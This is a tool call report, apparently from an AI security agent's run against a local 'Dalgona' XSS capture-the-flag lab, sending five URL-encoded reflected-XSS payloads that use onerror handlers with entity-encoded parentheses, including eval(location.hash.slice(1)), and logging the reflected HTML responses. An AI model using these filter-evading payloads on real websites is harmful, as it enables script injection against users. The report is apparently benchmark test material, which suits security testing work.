# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-1
- **Identifier**: xss_flag_extraction_variants
- **Call ID**: 3ENw6b67gyb099V8rLqqu60YZre

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32808
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 8192
method: GET
paths: |-
    /page?name=%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%2F%2FXSS%20autofocus%3D%22
    /page?name=%22%20onerror%3Dprompt%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
    /page?name=%22%20onerror%3Dconfirm%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
    /page?name=%22%20onerror%3Ddocument.write%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
    /page?name=%22%20onerror%3Deval%26%2340%3Blocation.hash.slice%26%2340%3B1%26%2341%3B%26%2341%3B%20autofocus%3D%22#alert('XSS')
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=%22%20onerror%3Deval%26%2340%3Blocation.hash.slice%26%2340%3B1%26%2341%3B%26%2341%3B%20autofocus%3D%22#alert('XSS') -> Status: 200, Size: 962 bytes
[info] [4/5] /page?name=%22%20onerror%3Ddocument.write%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 -> Status: 200, Size: 947 bytes
[info] [2/5] /page?name=%22%20onerror%3Dprompt%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 -> Status: 200, Size: 939 bytes
[info] [1/5] /page?name=%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%2F%2FXSS%20autofocus%3D%22 -> Status: 200, Size: 943 bytes
[info] [3/5] /page?name=%22%20onerror%3Dconfirm%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1106317551.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=%22%20onerror%3Deval%26%2340%3Blocation.hash.slice%26%2340%3B1%26%2341%3B%26%2341%3B%20autofocus%3D%22#alert('XSS')
Status: 200
Size: 962 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:41 GMT
Content-Length: 962


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="" onerror=eval&#40;location.hash.slice&#40;1&#41;&#41; autofocus="">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%22%20onerror%3Ddocument.write%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
Status: 200
Size: 947 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:41 GMT
Content-Length: 947


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="" onerror=document.write&#40;'XSS'&#41; autofocus="">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%22%20onerror%3Dprompt%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
Status: 200
Size: 939 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:41 GMT
Content-Length: 939


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="" onerror=prompt&#40;'XSS'&#41; autofocus="">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%2F%2FXSS%20autofocus%3D%22
Status: 200
Size: 943 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:41 GMT
Content-Length: 943


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="" onerror=alert&#40;'XSS'&#41;//XSS autofocus="">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%22%20onerror%3Dconfirm%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:22:41 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=%22%20onerror%3Deval%26%2340%3Bloc...   200      962       
[info] 4      /page?name=%22%20onerror%3Ddocument.write%26%...   200      947       
[info] 2      /page?name=%22%20onerror%3Dprompt%26%2340%3B%...   200      939       
[info] 1      /page?name=%22%20onerror%3Dalert%26%2340%3B%2...   200      943       
[info] 3      /page?name=%22%20onerror%3Dconfirm%26%2340%3B...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
